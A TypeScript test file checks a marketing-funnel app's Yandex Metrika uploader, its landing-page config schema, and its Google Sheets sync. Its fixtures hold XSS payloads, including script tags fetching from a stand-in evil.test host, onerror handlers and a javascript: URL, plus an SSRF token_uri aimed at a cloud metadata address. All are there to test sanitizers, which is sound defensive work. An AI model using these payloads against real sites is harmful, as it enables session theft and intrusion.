import { describe, expect, it, vi } from "vitest"
import { uploadMetrikaOfflineConversion } from "../src/funnel-leads/metrika-client"
import {
  DEFAULT_MINI_LANDING_CONFIG,
  isSafeWebOrRelativeUrl,
  miniLandingConfigSchema,
  resolveMiniLandingVariantConfig,
  sanitizeMiniLandingCss,
  sanitizeMiniLandingForCommunityImport,
} from "../src/funnel-leads/mini-landing-config"
import {
  createFunnelLeadFormRequest,
  submitPublicLeadRequest,
  updateFunnelLeadFormRequest,
} from "../src/funnel-leads/schema"
import { appendLeadRowToGoogleSheets } from "../src/funnel-leads/sheets-sync"

const STYLE_CLOSE_MATCH_RE = /<\/style/i

async function generateTestPkcs8Pem(): Promise<string> {
  const keyPair = await crypto.subtle.generateKey(
    {
      name: "RSASSA-PKCS1-v1_5",
      modulusLength: 2048,
      publicExponent: new Uint8Array([1, 0, 1]),
      hash: "SHA-256",
    },
    true,
    ["sign", "verify"],
  )
  const pkcs8 = await crypto.subtle.exportKey("pkcs8", keyPair.privateKey)
  const bytes = new Uint8Array(pkcs8)
  let binary = ""
  for (const b of bytes) {
    binary += String.fromCharCode(b)
  }
  return `-----BEGIN PRIVATE KEY-----\n${btoa(binary)}\n-----END PRIVATE KEY-----`
}

describe("Yandex Metrika offline conversion uploader", () => {
  it("uploads YCLID CSV when yclid is captured from Yandex Direct", async () => {
    const fetchMock = vi
      .fn()
      .mockResolvedValue(
        new Response(JSON.stringify({ uploading: { id: 1 } }), { status: 200 }),
      )

    const result = await uploadMetrikaOfflineConversion({
      counterId: "99887766",
      oauthToken: "y0_test_token",
      goalName: "ff_bot_registered",
      yclid: "1744556677889900",
      metrikaClientId: "17000011112222",
      occurredAt: new Date("2026-12-05T18:00:00.000Z"),
      fetchFn: fetchMock as unknown as typeof fetch,
    })

    expect(result).toEqual({
      uploaded: true,
      idType: "YCLID",
    })
    expect(fetchMock).toHaveBeenCalledTimes(1)
    const [url, init] = fetchMock.mock.calls[0] as [string, RequestInit]
    expect(url).toBe(
      "https://api-metrika.yandex.net/management/v1/counter/99887766/offline_conversions/upload?client_id_type=YCLID",
    )
    expect((init.headers as Record<string, string>).Authorization).toBe(
      "OAuth y0_test_token",
    )
    const form = init.body as FormData
    const file = form.get("file") as Blob
    const csvText = await file.text()
    expect(csvText).toContain("Yclid,Target,DateTime")
    expect(csvText).toContain("1744556677889900,ff_bot_registered,")
  })

  it("falls back to CLIENT_ID (_ym_uid) when yclid is absent", async () => {
    const fetchMock = vi
      .fn()
      .mockResolvedValue(
        new Response(JSON.stringify({ uploading: { id: 2 } }), { status: 200 }),
      )

    const result = await uploadMetrikaOfflineConversion({
      counterId: "99887766",
      oauthToken: "y0_test_token",
      goalName: "ff_site_lead",
      metrikaClientId: "17000099998888",
      fetchFn: fetchMock as unknown as typeof fetch,
    })

    expect(result).toEqual({
      uploaded: true,
      idType: "CLIENT_ID",
    })
    const [url, init] = fetchMock.mock.calls[0] as [string, RequestInit]
    expect(url).toContain("client_id_type=CLIENT_ID")
    const csvText = await ((init.body as FormData).get("file") as Blob).text()
    expect(csvText).toContain("ClientId,Target,DateTime")
    expect(csvText).toContain("17000099998888,ff_site_lead,")
  })
})

describe("Mini-landing config, URL safety & update schema", () => {
  it("accepts https, http, and single-slash relative paths while rejecting dangerous schemes", () => {
    expect(isSafeWebOrRelativeUrl("https://cdn.example.ru/avatar.webp")).toBe(
      true,
    )
    expect(isSafeWebOrRelativeUrl("http://localhost:3123/cover.png")).toBe(true)
    expect(isSafeWebOrRelativeUrl("/uploads/hero.jpg")).toBe(true)

    expect(isSafeWebOrRelativeUrl("javascript:alert(1)")).toBe(false)
    expect(isSafeWebOrRelativeUrl("data:text/html,<script>1</script>")).toBe(
      false,
    )
    expect(isSafeWebOrRelativeUrl("vbscript:msgbox(1)")).toBe(false)
    expect(isSafeWebOrRelativeUrl("//evil.example.com/phish")).toBe(false)

    expect(
      submitPublicLeadRequest.safeParse({
        landingUrl: "javascript:alert(document.cookie)",
      }).success,
    ).toBe(false)
    expect(
      submitPublicLeadRequest.safeParse({
        referrerUrl: "data:text/html,xss",
      }).success,
    ).toBe(false)
    expect(
      submitPublicLeadRequest.safeParse({
        landingUrl: "https://site.example.ru/offer",
        referrerUrl: "/promo",
      }).success,
    ).toBe(true)
  })

  it("populates backwards-compatible v1.2 defaults on miniLandingConfigSchema", () => {
    const parsed = miniLandingConfigSchema.parse({})
    expect(parsed.accentColor).toBe("indigo")
    expect(parsed.socialProofText).toBe("")
    expect(parsed.faqItems).toEqual([])
    expect(parsed.showPoweredByBadge).toBe(true)
    expect(DEFAULT_MINI_LANDING_CONFIG.accentColor).toBe("indigo")

    expect(
      miniLandingConfigSchema.safeParse({
        coverImageUrl: "javascript:alert(1)",
      }).success,
    ).toBe(false)

    const rich = miniLandingConfigSchema.parse({
      accentColor: "terracotta",
      coverImageUrl: "/images/cover.webp",
      socialProofText: "Уже скачали 1 800 маркетологов",
      faqItems: [
        {
          question: "Сколько стоит доступ?",
          answer: "Материалы открываются бесплатно сразу после подписки.",
        },
      ],
      showPoweredByBadge: false,
    })
    expect(rich.accentColor).toBe("terracotta")
    expect(rich.faqItems).toHaveLength(1)
    expect(rich.showPoweredByBadge).toBe(false)
  })

  it("preserves omitted fields as undefined in updateFunnelLeadFormRequest", () => {
    const createParsed = createFunnelLeadFormRequest.parse({
      name: "Mini Landing",
      slug: "my-mini",
      kind: "mini_landing",
    })
    expect(createParsed.kind).toBe("mini_landing")

    const patchParsed = updateFunnelLeadFormRequest.parse({
      id: "123456789",
      name: "Renamed Mini Landing",
    })
    expect(patchParsed.id).toBe("123456789")
    expect(patchParsed.name).toBe("Renamed Mini Landing")
    expect(patchParsed.kind).toBeUndefined()
    expect(patchParsed.allowedOrigins).toBeUndefined()
  })

  it("validates renderMode, customCss, customHeadHtml, customBodyHtml, and customHtml defaults & bounds", () => {
    const defaults = miniLandingConfigSchema.parse({})
    expect(defaults.renderMode).toBe("blocks")
    expect(defaults.customCss).toBe("")
    expect(defaults.customHeadHtml).toBe("")
    expect(defaults.customBodyHtml).toBe("")
    expect(defaults.customHtml).toBe("")

    const customMode = miniLandingConfigSchema.parse({
      renderMode: "custom_html",
      customCss: ".offer { color: #111315; }",
      customHeadHtml: "<script>window.__pixel = 1;</script>",
      customBodyHtml: '<div id="widget"></div>',
      customHtml:
        '<section><button type="button" data-ff-channel="telegram">Telegram</button></section>',
    })
    expect(customMode.renderMode).toBe("custom_html")
    expect(customMode.customCss).toContain(".offer")
    expect(customMode.customHeadHtml).toContain("__pixel")
    expect(customMode.customBodyHtml).toContain("widget")
    expect(customMode.customHtml).toContain('data-ff-channel="telegram"')

    expect(
      miniLandingConfigSchema.safeParse({
        renderMode: "invalid_mode",
      }).success,
    ).toBe(false)

    expect(
      miniLandingConfigSchema.safeParse({
        customCss: "a".repeat(50_001),
      }).success,
    ).toBe(false)

    expect(
      miniLandingConfigSchema.safeParse({
        customHtml: "a".repeat(150_001),
      }).success,
    ).toBe(false)
  })

  it("escapes </style> breakouts in sanitizeMiniLandingCss and strips XSS vectors in sanitizeMiniLandingForCommunityImport", () => {
    const rawCss =
      "body { background: #fff; } </style><script>alert(1)</script></STYLE >"
    const escapedCss = sanitizeMiniLandingCss(rawCss)
    expect(escapedCss).not.toMatch(STYLE_CLOSE_MATCH_RE)
    expect(escapedCss).toBe(
      "body { background: #fff; } <\\/style><script>alert(1)</script><\\/style >",
    )

    const maliciousConfig = miniLandingConfigSchema.parse({
      renderMode: "custom_html",
      customCss: ".box{}</style><img src=x onerror=alert(1)>",
      customHeadHtml: '<script src="https://evil.test/steal.js"></script>',
      customBodyHtml: "<script>fetch('https://evil.test')</script>",
      customHtml: [
        '<div class="hero" onclick="alert(1)">',
        '  <img src="https://cdn.example.ru/logo.png" onerror="steal()" />',
        '  <a href="javascript:alert(document.cookie)" data-ff-channel="max">Bad Link</a>',
        '  <iframe src="https://evil.test/frame"></iframe>',
        "  <script>window.pwn = true;</script>",
        '  <input type="tel" data-ff-input="phone" placeholder="+7 999 000-00-00" />',
        '  <button type="button" data-ff-channel="telegram">Забрать в Telegram</button>',
        "</div>",
      ].join("\n"),
    })

    const sanitized = sanitizeMiniLandingForCommunityImport(maliciousConfig)
    expect(sanitized.strippedExecutableCode).toBe(true)
    expect(sanitized.config.customHeadHtml).toBe("")
    expect(sanitized.config.customBodyHtml).toBe("")
    expect(sanitized.config.customCss).not.toMatch(STYLE_CLOSE_MATCH_RE)
    expect(sanitized.config.customHtml).not.toContain("<script")
    expect(sanitized.config.customHtml).not.toContain("<iframe")
    expect(sanitized.config.customHtml).not.toContain("onerror=")
    expect(sanitized.config.customHtml).not.toContain("onclick=")
    expect(sanitized.config.customHtml).not.toContain("javascript:")
    expect(sanitized.config.customHtml).toContain('data-ff-channel="telegram"')
    expect(sanitized.config.customHtml).toContain('data-ff-input="phone"')
    expect(sanitized.config.customHtml).toContain("Забрать в Telegram")

    const cleanConfig = miniLandingConfigSchema.parse({
      renderMode: "custom_html",
      customCss: ".hero { padding: 32px; }",
      customHtml:
        '<div class="hero"><button type="button" data-ff-channel="telegram">Telegram</button></div>',
    })
    const cleanResult = sanitizeMiniLandingForCommunityImport(cleanConfig)
    expect(cleanResult.strippedExecutableCode).toBe(false)
    expect(cleanResult.config.customHtml).toBe(cleanConfig.customHtml)
  })

  it("resolves A/B split variant overrides and validates abVariant on submitPublicLeadRequest", () => {
    const baseWithAb = miniLandingConfigSchema.parse({
      theme: "editorial_light",
      badgeText: "Доступ за 1 клик",
      headline: "Чек-лист запуска рекламы в 2026 году",
      subtitle: "Скачайте PDF в удобном мессенджере",
      telegramButtonLabel: "Открыть в Telegram",
      maxButtonLabel: "Открыть в MAX",
      abTest: {
        enabled: true,
        trafficSplitPercentB: 40,
        variantB: {
          theme: "warm_expert",
          headline: "Готовая схема окупаемости трафика за 7 дней",
          telegramButtonLabel: "Забрать схему в Telegram",
        },
      },
    })

    const resolvedA = resolveMiniLandingVariantConfig(baseWithAb, "a")
    expect(resolvedA.theme).toBe("editorial_light")
    expect(resolvedA.headline).toBe("Чек-лист запуска рекламы в 2026 году")
    expect(resolvedA.subtitle).toBe("Скачайте PDF в удобном мессенджере")
    expect(resolvedA.telegramButtonLabel).toBe("Открыть в Telegram")
    expect(resolvedA.maxButtonLabel).toBe("Открыть в MAX")

    const resolvedB = resolveMiniLandingVariantConfig(baseWithAb, "b")
    expect(resolvedB.theme).toBe("warm_expert")
    expect(resolvedB.headline).toBe(
      "Готовая схема окупаемости трафика за 7 дней",
    )
    // Partial overrides inherit omitted fields from Variant A
    expect(resolvedB.subtitle).toBe("Скачайте PDF в удобном мессенджере")
    expect(resolvedB.badgeText).toBe("Доступ за 1 клик")
    expect(resolvedB.telegramButtonLabel).toBe("Забрать схему в Telegram")
    expect(resolvedB.maxButtonLabel).toBe("Открыть в MAX")

    // When abTest.enabled is false, even variant "b" resolves to Variant A
    const disabledAb = miniLandingConfigSchema.parse({
      ...baseWithAb,
      abTest: {
        ...baseWithAb.abTest,
        enabled: false,
      },
    })
    const resolvedDisabled = resolveMiniLandingVariantConfig(disabledAb, "b")
    expect(resolvedDisabled.headline).toBe(
      "Чек-лист запуска рекламы в 2026 году",
    )
    expect(resolvedDisabled.theme).toBe("editorial_light")

    // Traffic split bounds (10..90)
    expect(
      miniLandingConfigSchema.safeParse({
        abTest: { enabled: true, trafficSplitPercentB: 5 },
      }).success,
    ).toBe(false)
    expect(
      miniLandingConfigSchema.safeParse({
        abTest: { enabled: true, trafficSplitPercentB: 95 },
      }).success,
    ).toBe(false)

    // Community import sanitizer also strips XSS inside variantB.customHtml
    const unsafeVariantB = miniLandingConfigSchema.parse({
      abTest: {
        enabled: true,
        variantB: {
          renderMode: "custom_html",
          customHtml:
            '<div onclick="alert(1)"><script>steal()</script><button data-ff-channel="telegram">TG</button></div>',
        },
      },
    })
    const sanitizedAb = sanitizeMiniLandingForCommunityImport(unsafeVariantB)
    expect(sanitizedAb.strippedExecutableCode).toBe(true)
    expect(sanitizedAb.config.abTest.variantB.customHtml).not.toContain(
      "<script",
    )
    expect(sanitizedAb.config.abTest.variantB.customHtml).not.toContain(
      "onclick=",
    )
    expect(sanitizedAb.config.abTest.variantB.customHtml).toContain(
      'data-ff-channel="telegram"',
    )

    // submitPublicLeadRequest abVariant validation
    expect(
      submitPublicLeadRequest.safeParse({
        chosenChannel: "telegram",
        abVariant: "a",
      }).success,
    ).toBe(true)
    expect(
      submitPublicLeadRequest.safeParse({
        chosenChannel: "max",
        abVariant: "b",
      }).success,
    ).toBe(true)
    expect(
      submitPublicLeadRequest.safeParse({
        chosenChannel: "telegram",
      }).success,
    ).toBe(true)
    expect(
      submitPublicLeadRequest.safeParse({
        chosenChannel: "telegram",
        abVariant: "c",
      }).success,
    ).toBe(false)
  })
})

describe("Google Sheets sync SSRF & error sanitization", () => {
  it("ignores attacker-supplied token_uri and pins https://oauth2.googleapis.com/token", async () => {
    const privateKeyPem = await generateTestPkcs8Pem()
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ access_token: "ya29.mock_token" }), {
          status: 200,
        }),
      )
      .mockResolvedValueOnce(
        new Response(JSON.stringify({ updates: { updatedRows: 1 } }), {
          status: 200,
        }),
      )

    await appendLeadRowToGoogleSheets({
      spreadsheetId: "sheet-123",
      sheetTab: "Лиды",
      serviceAccountJson: JSON.stringify({
        client_email: "bot@project.iam.gserviceaccount.com",
        private_key: privateKeyPem,
        token_uri: "http://169.254.169.254/latest/meta-data/iam",
      }),
      values: ["2026-12-06", "Заявка", "+79990001122"],
      fetchFn: fetchMock as unknown as typeof fetch,
    })

    expect(fetchMock).toHaveBeenCalledTimes(2)
    expect(fetchMock.mock.calls[0]?.[0]).toBe(
      "https://oauth2.googleapis.com/token",
    )
  })

  it("sanitizes and truncates non-2xx upstream error responses", async () => {
    const privateKeyPem = await generateTestPkcs8Pem()
    const fetchMock = vi
      .fn()
      .mockResolvedValueOnce(
        new Response(
          "<html><body>Internal Secret ya29.super_secret_token_value</body></html>",
          { status: 502 },
        ),
      )

    await expect(
      appendLeadRowToGoogleSheets({
        spreadsheetId: "sheet-123",
        sheetTab: "Лиды",
        serviceAccountJson: JSON.stringify({
          client_email: "bot@project.iam.gserviceaccount.com",
          private_key: privateKeyPem,
        }),
        values: ["row"],
        fetchFn: fetchMock as unknown as typeof fetch,
      }),
    ).rejects.toThrow(
      "Google OAuth token exchange failed (502): non-JSON upstream error response",
    )
  })
})
